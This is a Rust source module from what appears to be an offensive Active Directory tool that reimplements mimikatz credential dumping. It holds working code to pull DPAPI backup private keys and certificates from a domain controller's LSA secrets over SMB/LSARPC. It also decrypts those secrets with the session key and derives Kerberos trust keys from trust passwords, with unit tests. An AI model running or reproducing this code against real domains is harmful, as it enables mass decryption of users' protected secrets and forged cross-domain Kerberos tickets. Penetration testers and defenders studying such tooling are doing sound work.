//! Remote LSA private-data retrieval (mimikatz `lsadump::backupkeys`
//! parity) and trust-key derivation (`lsadump::trust` helper).
//!
//! The LSARPC `LsarRetrievePrivateData` (opnum 43) call over an authenticated
//! SMB session returns LSA private data encrypted with the SMB session key
//! ([MS-LSAD] 5.1.2). For domain controllers the relevant values are:
//!
//! - `G$BCKUPKEY_PREFERRED` -- GUID of the current DPAPI backup key.
//! - `G$BCKUPKEY_P` -- GUID of the legacy compatibility key.
//! - `G$BCKUPKEY_{GUID}` -- key material: version 1 legacy key (`P_BACKUP_KEY`)
//!   or version 2 preferred key (`PREFERRED_BACKUP_KEY` = PKCS#1 private key
//!   blob + DER X.509 certificate).
//!
//! Trust keys (`lsadump::trust`) are derived from a clear-text trust password
//! (UTF-16LE `LSA_AUTH_INFORMATION.AuthInfo`) with the inter-realm salt
//! `<FROM>krbtgt<TO>` (both DNS domains uppercased) for AES256, AES128 and
//! RC4-HMAC.

use crate::error::{OverthroneError, Result};
use crate::proto::epm::{build_rpc_bind, build_rpc_request, is_bind_accepted};
use crate::proto::smb::SmbSession;
use des::Des;
use des::cipher::generic_array::GenericArray;
use des::cipher::{BlockDecrypt, KeyInit};
use tracing::{debug, info};

const LSARPC_UUID: [u8; 16] = [
    0x78, 0x57, 0x34, 0x12, 0x34, 0x12, 0xcd, 0xab, 0xef, 0x00, 0x01, 0x23, 0x45, 0x67, 0x89, 0xab,
];
const LSARPC_VERSION: (u16, u16) = (0, 0);
const POLICY_GET_PRIVATE_INFORMATION: u32 = 0x0000_0004;
const OPNUM_LSAR_OPEN_POLICY2: u16 = 44;
const OPNUM_LSAR_RETRIEVE_PRIVATE_DATA: u16 = 43;
const OPNUM_LSAR_CLOSE: u16 = 0;

/// A DPAPI backup key exported from a domain controller.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct BackupKeyExport {
    /// Secret name (`G$BCKUPKEY_{GUID}`).
    pub secret_name: String,
    /// Backup-key GUID formatted with braces.
    pub guid: String,
    /// Structure version inside the secret (1 = legacy, 2 = preferred).
    pub version: u32,
    /// PVK private key (with PVK header for version 2).
    pub pvk: Vec<u8>,
    /// DER-encoded X.509 backup-key certificate (version 2 only).
    pub cert_der: Vec<u8>,
    /// Raw key/secret material as returned by LSA after decryption.
    pub raw_secret: Vec<u8>,
}

/// Trust authentication entry ([MS-LSAD] `LSA_AUTH_INFORMATION`).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct TrustAuthEntry {
    /// Last update time (Windows FILETIME).
    pub last_update_time: u64,
    /// 1 = NT4OWF, 2 = CLEAR, 3 = VERSION.
    pub auth_type: u32,
    /// Raw authentication information.
    pub auth_info: Vec<u8>,
}

/// Kerberos keys derived from a clear-text trust password.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct TrustKeys {
    /// Clear-text password (UTF-8).
    pub password: String,
    /// Kerberos inter-realm salt (`FROMkrbtgtTO`, uppercased).
    pub salt: String,
    /// etype 18 AES256 key.
    pub aes256: [u8; 32],
    /// etype 17 AES128 key.
    pub aes128: [u8; 16],
    /// etype 23 RC4-HMAC key (NT hash of the password).
    pub rc4: [u8; 16],
}

/// Decrypt an LSARPC private-data blob with the SMB session key ([MS-LSAD] 5.1.2).
///
/// The key stream advances 7 bytes per 8-byte DES block, wrapping back to the
/// start when fewer than 7 key bytes remain (matching mimikatz/Impacket
/// `decryptSecret`).
pub fn decrypt_secret_with_session_key(session_key: &[u8], data: &[u8]) -> Result<Vec<u8>> {
    if session_key.is_empty() {
        return Err(OverthroneError::custom(
            "cannot decrypt LSA private data: SMB session key is empty",
        ));
    }
    if data.is_empty() || data.len() % 8 != 0 {
        return Err(OverthroneError::custom(format!(
            "invalid LSA private-data length {} (must be a non-zero multiple of 8)",
            data.len()
        )));
    }
    let mut plain = Vec::with_capacity(data.len());
    let mut key_offset = 0usize;
    for block in data.chunks_exact(8) {
        let mut key7 = [0u8; 7];
        for (i, b) in key7.iter_mut().enumerate() {
            *b = session_key[(key_offset + i) % session_key.len()];
        }
        let des_key = expand_des_key(&key7);
        let cipher = Des::new(GenericArray::from_slice(&des_key));
        let mut b = GenericArray::clone_from_slice(block);
        cipher.decrypt_block(&mut b);
        plain.extend_from_slice(&b);

        key_offset += 7;
        if session_key.len().saturating_sub(key_offset) < 7 {
            key_offset = session_key.len() - key_offset;
            if key_offset >= session_key.len() {
                key_offset = 0;
            }
        }
    }
    // LSA_SECRET_XP: Length (u32) + Version (u32) + Secret[Length].
    if plain.len() >= 8 {
        let len = u32::from_le_bytes([plain[0], plain[1], plain[2], plain[3]]) as usize;
        if len > 0 && 8 + len <= plain.len() {
            return Ok(plain[8..8 + len].to_vec());
        }
    }
    Ok(plain)
}

/// Expand a 7-byte key into an 8-byte DES key (as in `transformKey`).
fn expand_des_key(k: &[u8; 7]) -> [u8; 8] {
    let spread = [
        k[0] >> 1,
        ((k[0] & 0x01) << 6) | (k[1] >> 2),
        ((k[1] & 0x03) << 5) | (k[2] >> 3),
        ((k[2] & 0x07) << 4) | (k[3] >> 4),
        ((k[3] & 0x0f) << 3) | (k[4] >> 5),
        ((k[4] & 0x1f) << 2) | (k[5] >> 6),
        ((k[5] & 0x3f) << 1) | (k[6] >> 7),
        k[6] & 0x7f,
    ];
    let mut out = [0u8; 8];
    for (i, v) in spread.iter().enumerate() {
        out[i] = (*v << 1) & 0xfe;
    }
    out
}

/// Build an `LsarOpenPolicy2` request for the given desired access.
pub(crate) fn build_open_policy_request(desired_access: u32) -> Vec<u8> {
    let mut stub = Vec::with_capacity(32);
    // SystemName: unique LPWSTR, NULL.
    stub.extend_from_slice(&0u32.to_le_bytes());
    // LSAPR_OBJECT_ATTRIBUTES: 6 DWORDs (all NULL / zero).
    stub.extend_from_slice(&[0u8; 24]);
    stub.extend_from_slice(&desired_access.to_le_bytes());
    build_rpc_request(OPNUM_LSAR_OPEN_POLICY2, &stub)
}

/// Build an `LsarRetrievePrivateData` request for one LSA secret name.
pub(crate) fn build_retrieve_private_data_request(handle: &[u8], key_name: &str) -> Vec<u8> {
    let mut stub = Vec::with_capacity(64);
    let mut handle20 = [0u8; 20];
    let n = handle.len().min(20);
    handle20[..n].copy_from_slice(&handle[..n]);
    stub.extend_from_slice(&handle20);

    let utf16: Vec<u16> = key_name.encode_utf16().collect();
    let byte_len = (utf16.len() * 2) as u16;
    // RPC_UNICODE_STRING: Length, MaximumLength, Buffer (unique LPWSTR).
    stub.extend_from_slice(&byte_len.to_le_bytes());
    stub.extend_from_slice(&byte_len.to_le_bytes());
    let str_ref = 0x0002_0000u32;
    stub.extend_from_slice(&str_ref.to_le_bytes());
    // EncryptedData: NULL pointer.
    stub.extend_from_slice(&0u32.to_le_bytes());

    // Deferred WSTR: MaximumCount, Offset, ActualCount, UTF-16LE data.
    let count = utf16.len() as u32;
    stub.extend_from_slice(&count.to_le_bytes());
    stub.extend_from_slice(&0u32.to_le_bytes());
    stub.extend_from_slice(&count.to_le_bytes());
    for unit in &utf16 {
        stub.extend_from_slice(&unit.to_le_bytes());
    }
    while stub.len() % 4 != 0 {
        stub.push(0);
    }
    build_rpc_request(OPNUM_LSAR_RETRIEVE_PRIVATE_DATA, &stub)
}

/// Parse the encrypted data buffer from an `LsarRetrievePrivateData` response.
pub(crate) fn parse_retrieve_private_data_response(resp: &[u8]) -> Result<Vec<u8>> {
    if resp.len() < 24 + 8 {
        return Err(OverthroneError::custom(
            "LsarRetrievePrivateData response too short",
        ));
    }
    if resp.get(2) == Some(&3) {
        let status = resp
            .get(24..28)
            .map(|b| u32::from_le_bytes([b[0], b[1], b[2], b[3]]))
            .unwrap_or(0);
        return Err(OverthroneError::custom(format!(
            "LsarRetrievePrivateData RPC fault: status=0x{status:08x}"
        )));
    }
    let frag_len = u16::from_le_bytes([resp[8], resp[9]]) as usize;
    let auth_len = u16::from_le_bytes([resp[10], resp[11]]) as usize;
    let end = frag_len.min(resp.len()).saturating_sub(auth_len);
    if end < 24 + 8 {
        return Err(OverthroneError::custom(
            "LsarRetrievePrivateData response has no stub",
        ));
    }
    let stub = &resp[24..end];
    let ptr = u32::from_le_bytes([stub[0], stub[1], stub[2], stub[3]]);
    let status = u32::from_le_bytes([stub[4], stub[5], stub[6], stub[7]]);
    if status != 0 {
        return Err(OverthroneError::custom(format!(
            "LsarRetrievePrivateData failed: NTSTATUS 0x{status:08x}"
        )));
    }
    if ptr == 0 || stub.len() < 24 {
        return Err(OverthroneError::custom(
            "LsarRetrievePrivateData returned NULL data",
        ));
    }
    // Deferred LSAPR_CR_CIPHER_VALUE: Length, MaximumLength, Buffer pointer,
    // then a conformant byte array: MaximumCount, bytes.
    let length = u32::from_le_bytes([stub[8], stub[9], stub[10], stub[11]]) as usize;
    if stub.len() < 24 + length {
        return Err(OverthroneError::custom(format!(
            "LsarRetrievePrivateData buffer truncated (need {}, have {})",
            length,
            stub.len().saturating_sub(24)
        )));
    }
    Ok(stub[24..24 + length].to_vec())
}

fn extract_policy_handle(resp: &[u8]) -> Option<[u8; 20]> {
    if resp.len() < 24 {
        return None;
    }
    // NDR stub starts at offset 24; the context handle is the first field.
    let mut candidates = Vec::new();
    if resp.len() >= 44 {
        candidates.push(24usize);
    }
    if resp.len() >= 48 {
        candidates.push(28usize);
    }
    for off in candidates {
        let mut h = [0u8; 20];
        h.copy_from_slice(&resp[off..off + 20]);
        if h.iter().any(|&b| b != 0) {
            return Some(h);
        }
    }
    None
}

/// Retrieve one LSA private-data value from `smb` using a persistent `lsarpc`
/// pipe (bind + OpenPolicy2 + RetrievePrivateData + Close).
pub async fn retrieve_lsa_private_data(smb: &SmbSession, key_name: &str) -> Result<Vec<u8>> {
    let session_key = smb.session_key().filter(|k| !k.is_empty()).ok_or_else(|| {
        OverthroneError::custom(
            "LSARPC private data needs an SMB session key (use password or NT hash auth)",
        )
    })?;

    let fid = smb.open_pipe_persistent("lsarpc").await?;
    let result = retrieve_with_persistent_pipe(smb, &fid, key_name, &session_key).await;
    let _ = smb.close_pipe_persistent(&fid).await;
    result
}

async fn retrieve_with_persistent_pipe(
    smb: &SmbSession,
    fid: &[u8; 32],
    key_name: &str,
    session_key: &[u8],
) -> Result<Vec<u8>> {
    let bind = build_rpc_bind(&LSARPC_UUID, LSARPC_VERSION.0, LSARPC_VERSION.1);
    let bind_resp = smb.ioctl_pipe_persistent(fid, &bind).await?;
    if !is_bind_accepted(&bind_resp) {
        return Err(OverthroneError::Rpc {
            target: smb.target.clone(),
            reason: "LSARPC bind rejected".into(),
        });
    }
    debug!("LSARPC bind accepted on {}", smb.target);

    let open = build_open_policy_request(POLICY_GET_PRIVATE_INFORMATION);
    let open_resp = smb.ioctl_pipe_persistent(fid, &open).await?;
    let handle = extract_policy_handle(&open_resp).ok_or_else(|| OverthroneError::Rpc {
        target: smb.target.clone(),
        reason: "LsarOpenPolicy2 failed (no policy handle)".into(),
    })?;

    let req = build_retrieve_private_data_request(&handle, key_name);
    let resp = smb.ioctl_pipe_persistent(fid, &req).await?;
    let encrypted = parse_retrieve_private_data_response(&resp)?;
    let decrypted = decrypt_secret_with_session_key(session_key, &encrypted)?;

    // Best-effort close.
    let close = build_rpc_request(OPNUM_LSAR_CLOSE, &handle);
    let _ = smb.ioctl_pipe_persistent(fid, &close).await;
    Ok(decrypted)
}

fn format_guid(bytes: &[u8]) -> Option<String> {
    if bytes.len() < 16 {
        return None;
    }
    Some(format!(
        "{{{:02X}{:02X}{:02X}{:02X}-{:02X}{:02X}-{:02X}{:02X}-{:02X}{:02X}-{:02X}{:02X}{:02X}{:02X}{:02X}{:02X}}}",
        bytes[3],
        bytes[2],
        bytes[1],
        bytes[0],
        bytes[5],
        bytes[4],
        bytes[7],
        bytes[6],
        bytes[8],
        bytes[9],
        bytes[10],
        bytes[11],
        bytes[12],
        bytes[13],
        bytes[14],
        bytes[15]
    ))
}

/// Build a PVK file header around a raw private-key blob (24-byte header).
fn build_pvk_header(key_len: u32) -> Vec<u8> {
    let mut hdr = Vec::with_capacity(24);
    hdr.extend_from_slice(&0xb0b5_f11eu32.to_le_bytes()); // dwMagic
    hdr.extend_from_slice(&0u32.to_le_bytes()); // dwVersion
    hdr.extend_from_slice(&1u32.to_le_bytes()); // dwKeySpec = AT_KEYEXCHANGE
    hdr.extend_from_slice(&0u32.to_le_bytes()); // dwEncryptType
    hdr.extend_from_slice(&0u32.to_le_bytes()); // cbEncryptData
    hdr.extend_from_slice(&key_len.to_le_bytes()); // cbPvk
    hdr
}

/// Parse the decrypted `G$BCKUPKEY_{GUID}` secret into a [`BackupKeyExport`].
pub fn parse_backup_key_secret(secret_name: &str, secret: &[u8]) -> Result<BackupKeyExport> {
    if secret.len() < 4 {
        return Err(OverthroneError::custom("backup-key secret too short"));
    }
    let guid = secret_name
        .strip_prefix("G$BCKUPKEY_")
        .unwrap_or(secret_name)
        .trim_matches(|c| c == '{' || c == '}')
        .to_string();
    let version = u32::from_le_bytes([secret[0], secret[1], secret[2], secret[3]]);
    match version {
        1 => Ok(BackupKeyExport {
            secret_name: secret_name.to_string(),
            guid,
            version,
            pvk: secret[4..].to_vec(),
            cert_der: Vec::new(),
            raw_secret: secret.to_vec(),
        }),
        2 => {
            if secret.len() < 12 {
                return Err(OverthroneError::custom(
                    "preferred backup-key secret too short",
                ));
            }
            let key_len = u32::from_le_bytes([secret[4], secret[5], secret[6], secret[7]]) as usize;
            let cert_len =
                u32::from_le_bytes([secret[8], secret[9], secret[10], secret[11]]) as usize;
            let data = &secret[12..];
            if key_len + cert_len > data.len() {
                return Err(OverthroneError::custom(format!(
                    "backup-key lengths exceed secret (key={key_len}, cert={cert_len}, data={})",
                    data.len()
                )));
            }
            let mut pvk = build_pvk_header(key_len as u32);
            pvk.extend_from_slice(&data[..key_len]);
            Ok(BackupKeyExport {
                secret_name: secret_name.to_string(),
                guid,
                version,
                pvk,
                cert_der: data[key_len..key_len + cert_len].to_vec(),
                raw_secret: secret.to_vec(),
            })
        }
        other => Err(OverthroneError::custom(format!(
            "unsupported backup-key version {other}"
        ))),
    }
}

/// Export the current and legacy DPAPI backup keys from a domain controller.
///
/// Uses `G$BCKUPKEY_PREFERRED` / `G$BCKUPKEY_P` to discover the key GUIDs, then
/// retrieves `G$BCKUPKEY_{GUID}` for each. Requires an elevated domain account
/// on the target DC (SeMachineAccountPrivilege / Domain Admin).
pub async fn retrieve_remote_backup_keys(smb: &SmbSession) -> Result<Vec<BackupKeyExport>> {
    let session_key = smb
        .session_key()
        .ok_or_else(|| OverthroneError::custom("backup-key export needs an SMB session key"))?;

    let fid = smb.open_pipe_persistent("lsarpc").await?;
    let result = async {
        let mut keys = Vec::new();
        let mut seen = std::collections::HashSet::new();
        for preferred in ["G$BCKUPKEY_PREFERRED", "G$BCKUPKEY_P"] {
            let guid_secret =
                match retrieve_with_persistent_pipe(smb, &fid, preferred, &session_key).await {
                    Ok(v) => v,
                    Err(e) => {
                        debug!("backupkeys: {preferred} unavailable: {e}");
                        continue;
                    }
                };
            let Some(guid) = format_guid(&guid_secret) else {
                debug!(
                    "backupkeys: {preferred} returned {} bytes (no GUID)",
                    guid_secret.len()
                );
                continue;
            };
            if !seen.insert(guid.clone()) {
                continue;
            }
            let secret_name = format!("G$BCKUPKEY_{guid}");
            match retrieve_with_persistent_pipe(smb, &fid, &secret_name, &session_key).await {
                Ok(secret) => {
                    let export = parse_backup_key_secret(&secret_name, &secret)?;
                    info!(
                        "Exported DPAPI backup key {} (version {}, pvk {} bytes, cert {} bytes)",
                        export.guid,
                        export.version,
                        export.pvk.len(),
                        export.cert_der.len()
                    );
                    keys.push(export);
                }
                Err(e) => debug!("backupkeys: {secret_name} unavailable: {e}"),
            }
        }
        Ok::<_, OverthroneError>(keys)
    }
    .await;
    let _ = smb.close_pipe_persistent(&fid).await;
    result
}

/// Parse a sequence of `LSA_AUTH_INFORMATION` records (`FILETIME u64`,
/// `AuthType u32`, `AuthInfoLength u32`, `AuthInfo[AuthInfoLength]`).
pub fn parse_trust_auth_entries(blob: &[u8]) -> Vec<TrustAuthEntry> {
    let mut out = Vec::new();
    let mut pos = 0usize;
    while pos + 16 <= blob.len() {
        let ft = u64::from_le_bytes(blob[pos..pos + 8].try_into().unwrap());
        let auth_type = u32::from_le_bytes(blob[pos + 8..pos + 12].try_into().unwrap());
        let len = u32::from_le_bytes(blob[pos + 12..pos + 16].try_into().unwrap()) as usize;
        if auth_type > 8 || len > blob.len().saturating_sub(pos + 16) {
            break;
        }
        let info = blob[pos + 16..pos + 16 + len].to_vec();
        out.push(TrustAuthEntry {
            last_update_time: ft,
            auth_type,
            auth_info: info,
        });
        pos += 16 + len;
    }
    out
}

/// Derive the Kerberos trust keys from a clear-text trust password.
///
/// `password` is the UTF-8 password; for `LSA_AUTH_INFORMATION` with
/// `auth_type == 2` decode `auth_info` as UTF-16LE first. Salt is
/// `<FROM>krbtgt<TO>` with both DNS domains uppercased, matching mimikatz
/// `lsadump::trust`.
pub fn derive_trust_keys(password: &str, from_domain: &str, to_domain: &str) -> TrustKeys {
    let salt = format!(
        "{}{}{}",
        from_domain.to_uppercase(),
        "krbtgt",
        to_domain.to_uppercase()
    );
    let aes256 = crate::crypto::aes_cts::derive_key_aes256(password, &salt);
    let aes128 = crate::crypto::aes_cts::derive_key_aes128(password, &salt);
    let rc4: [u8; 16] = crate::proto::ntlm::nt_hash(password)
        .try_into()
        .expect("NT hash is 16 bytes");
    TrustKeys {
        password: password.to_string(),
        salt,
        aes256,
        aes128,
        rc4,
    }
}

/// Decode a clear-text trust password from `LSA_AUTH_INFORMATION.AuthInfo`.
pub fn decode_clear_trust_password(auth_info: &[u8]) -> Option<String> {
    if auth_info.len() < 2 || auth_info.len() % 2 != 0 {
        return None;
    }
    let (chunks, _) = auth_info.as_chunks::<2>();
    let units: Vec<u16> = chunks.iter().map(|c| u16::from_le_bytes(*c)).collect();
    let s = String::from_utf16_lossy(&units);
    let s = s.trim_end_matches('\0').to_string();
    if s.is_empty() { None } else { Some(s) }
}

/// Convenience: derive trust keys straight from a raw LSA auth blob entry.
pub fn trust_keys_from_auth_entry(
    entry: &TrustAuthEntry,
    from_domain: &str,
    to_domain: &str,
) -> Option<TrustKeys> {
    if entry.auth_type != 2 {
        return None;
    }
    let password = decode_clear_trust_password(&entry.auth_info)?;
    Some(derive_trust_keys(&password, from_domain, to_domain))
}

/// Format a trust key set the way mimikatz `lsadump::trust` prints it.
pub fn format_trust_keys(t: &TrustKeys) -> String {
    format!(
        "Password (clear): {}\nSalt: {}\n  aes256-cts-hmac-sha1-96: {}\n  aes128-cts-hmac-sha1-96: {}\n  rc4-hmac: {}",
        t.password,
        t.salt,
        hex::encode(t.aes256),
        hex::encode(t.aes128),
        hex::encode(t.rc4),
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn des_secret_roundtrip_matches_lsad_layout() {
        let key: Vec<u8> = (0u8..16).collect();
        let secret = b"TrustPass123";
        let mut plain = Vec::new();
        plain.extend_from_slice(&(secret.len() as u32).to_le_bytes());
        plain.extend_from_slice(&1u32.to_le_bytes());
        plain.extend_from_slice(secret);
        while plain.len() % 8 != 0 {
            plain.push(0);
        }
        // Encrypt using the same 7-byte advancing key schedule.
        let mut ciphertext = Vec::new();
        let mut key_offset = 0usize;
        for block in plain.chunks_exact(8) {
            let mut k7 = [0u8; 7];
            for (i, b) in k7.iter_mut().enumerate() {
                *b = key[(key_offset + i) % key.len()];
            }
            let dk = expand_des_key(&k7);
            let cipher = Des::new(GenericArray::from_slice(&dk));
            let mut b = GenericArray::clone_from_slice(block);
            use des::cipher::BlockEncrypt;
            cipher.encrypt_block(&mut b);
            ciphertext.extend_from_slice(&b);
            key_offset += 7;
            if key.len().saturating_sub(key_offset) < 7 {
                key_offset = key.len() - key_offset;
                if key_offset >= key.len() {
                    key_offset = 0;
                }
            }
        }
        let out = decrypt_secret_with_session_key(&key, &ciphertext).unwrap();
        assert_eq!(out, secret);
    }

    #[test]
    fn open_policy_and_retrieve_requests_encode_opnums() {
        let open = build_open_policy_request(POLICY_GET_PRIVATE_INFORMATION);
        assert_eq!(open[2], 0); // Request
        // opnum is at offset 22..24
        assert_eq!(u16::from_le_bytes([open[22], open[23]]), 44);
        // desired access at end of stub
        assert_eq!(&open[open.len() - 4..], &4u32.to_le_bytes());

        let handle = [0x22u8; 20];
        let ret = build_retrieve_private_data_request(&handle, "G$BCKUPKEY_PREFERRED");
        assert_eq!(u16::from_le_bytes([ret[22], ret[23]]), 43);
        assert_eq!(&ret[24..44], &handle);
        // Length and MaximumLength of RPC_UNICODE_STRING
        let name_len = "G$BCKUPKEY_PREFERRED".len() * 2;
        assert_eq!(u16::from_le_bytes([ret[44], ret[45]]) as usize, name_len);
        assert!(ret.windows(name_len).any(|w| {
            let (chunks, _) = w.as_chunks::<2>();
            chunks
                .iter()
                .map(|c| u16::from_le_bytes(*c))
                .eq("G$BCKUPKEY_PREFERRED".encode_utf16())
        }));
    }

    #[test]
    fn parse_retrieve_response_extracts_cipher_value() {
        let payload = vec![0xAAu8; 16];
        let mut stub = Vec::new();
        stub.extend_from_slice(&0x0002_0000u32.to_le_bytes()); // ptr
        stub.extend_from_slice(&0u32.to_le_bytes()); // NTSTATUS
        stub.extend_from_slice(&(payload.len() as u32).to_le_bytes());
        stub.extend_from_slice(&(payload.len() as u32).to_le_bytes());
        stub.extend_from_slice(&0x0002_0004u32.to_le_bytes()); // buffer ptr
        stub.extend_from_slice(&(payload.len() as u32).to_le_bytes()); // max count
        stub.extend_from_slice(&payload);
        let mut resp = vec![0u8; 24];
        resp[2] = 0; // Response
        let frag_len = (24 + stub.len()) as u16;
        resp[8..10].copy_from_slice(&frag_len.to_le_bytes());
        resp[10..12].copy_from_slice(&0u16.to_le_bytes());
        resp.extend_from_slice(&stub);
        assert_eq!(
            parse_retrieve_private_data_response(&resp).unwrap(),
            payload
        );
    }

    #[test]
    fn backup_key_v2_secret_builds_pvk_and_keeps_cert() {
        let raw_key = vec![0x30, 0x82, 0x01, 0x02];
        let cert = vec![0x30, 0x82, 0x03, 0x04];
        let mut secret = Vec::new();
        secret.extend_from_slice(&2u32.to_le_bytes());
        secret.extend_from_slice(&(raw_key.len() as u32).to_le_bytes());
        secret.extend_from_slice(&(cert.len() as u32).to_le_bytes());
        secret.extend_from_slice(&raw_key);
        secret.extend_from_slice(&cert);
        let export =
            parse_backup_key_secret("G$BCKUPKEY_{44332211-6655-8877-1122-334455667788}", &secret)
                .unwrap();
        assert_eq!(export.version, 2);
        assert_eq!(export.cert_der, cert);
        assert_eq!(&export.pvk[..4], &0xb0b5_f11eu32.to_le_bytes());
        assert_eq!(&export.pvk[24..], &raw_key[..]);
    }

    #[test]
    fn backup_key_v1_secret_returns_raw_key() {
        let mut secret = vec![1, 0, 0, 0];
        secret.extend_from_slice(&[0x41; 32]);
        let export = parse_backup_key_secret("G$BCKUPKEY_{A}", &secret).unwrap();
        assert_eq!(export.version, 1);
        assert_eq!(export.pvk.len(), 32);
        assert!(export.cert_der.is_empty());
    }

    #[test]
    fn remote_secret_roundtrip_uses_session_key_cycle() {
        let key = b"0123456789abcdef";
        // Build a synthetic LSA_SECRET_XP and encrypt with same schedule.
        let secret = b"G$BCKUPKEY_PREFERRED-secret";
        let mut plain = Vec::new();
        plain.extend_from_slice(&(secret.len() as u32).to_le_bytes());
        plain.extend_from_slice(&1u32.to_le_bytes());
        plain.extend_from_slice(secret);
        while plain.len() % 8 != 0 {
            plain.push(0);
        }
        use des::cipher::BlockEncrypt;
        let mut ct = Vec::new();
        let mut off = 0usize;
        for block in plain.chunks_exact(8) {
            let mut k7 = [0u8; 7];
            for (i, b) in k7.iter_mut().enumerate() {
                *b = key[(off + i) % key.len()];
            }
            let cipher = Des::new(GenericArray::from_slice(&expand_des_key(&k7)));
            let mut b = GenericArray::clone_from_slice(block);
            cipher.encrypt_block(&mut b);
            ct.extend_from_slice(&b);
            off += 7;
            if key.len().saturating_sub(off) < 7 {
                off = key.len() - off;
            }
        }
        let out = decrypt_secret_with_session_key(key, &ct).unwrap();
        assert_eq!(out, secret);
    }

    #[test]
    fn trust_auth_entries_and_keys_derive() {
        let password = "TrustP@ss1";
        let utf16: Vec<u8> = password
            .encode_utf16()
            .flat_map(|u| u.to_le_bytes())
            .collect();
        let mut blob = Vec::new();
        blob.extend_from_slice(&0x01d9_0000_0000_0000u64.to_le_bytes());
        blob.extend_from_slice(&2u32.to_le_bytes());
        blob.extend_from_slice(&(utf16.len() as u32).to_le_bytes());
        blob.extend_from_slice(&utf16);
        let entries = parse_trust_auth_entries(&blob);
        assert_eq!(entries.len(), 1);
        assert_eq!(entries[0].auth_type, 2);
        let keys = trust_keys_from_auth_entry(&entries[0], "corp.local", "partner.local")
            .expect("clear trust password");
        assert_eq!(keys.salt, "CORP.LOCALkrbtgtPARTNER.LOCAL");
        assert_eq!(keys.aes256.len(), 32);
        assert_eq!(keys.aes128.len(), 16);
        assert_eq!(
            hex::encode(keys.rc4),
            hex::encode(crate::proto::ntlm::nt_hash(password))
        );
        let formatted = format_trust_keys(&keys);
        assert!(formatted.contains("aes256-cts-hmac-sha1-96"));
        assert!(formatted.contains(&hex::encode(keys.aes256)));
    }

    #[test]
    fn guid_formatting_is_little_endian() {
        let g = [
            0x11u8, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc, 0xdd, 0xee,
            0xff, 0x00,
        ];
        assert_eq!(
            format_guid(&g).unwrap(),
            "{44332211-6655-8877-99AA-BBCCDDEEFF00}"
        );
    }
}
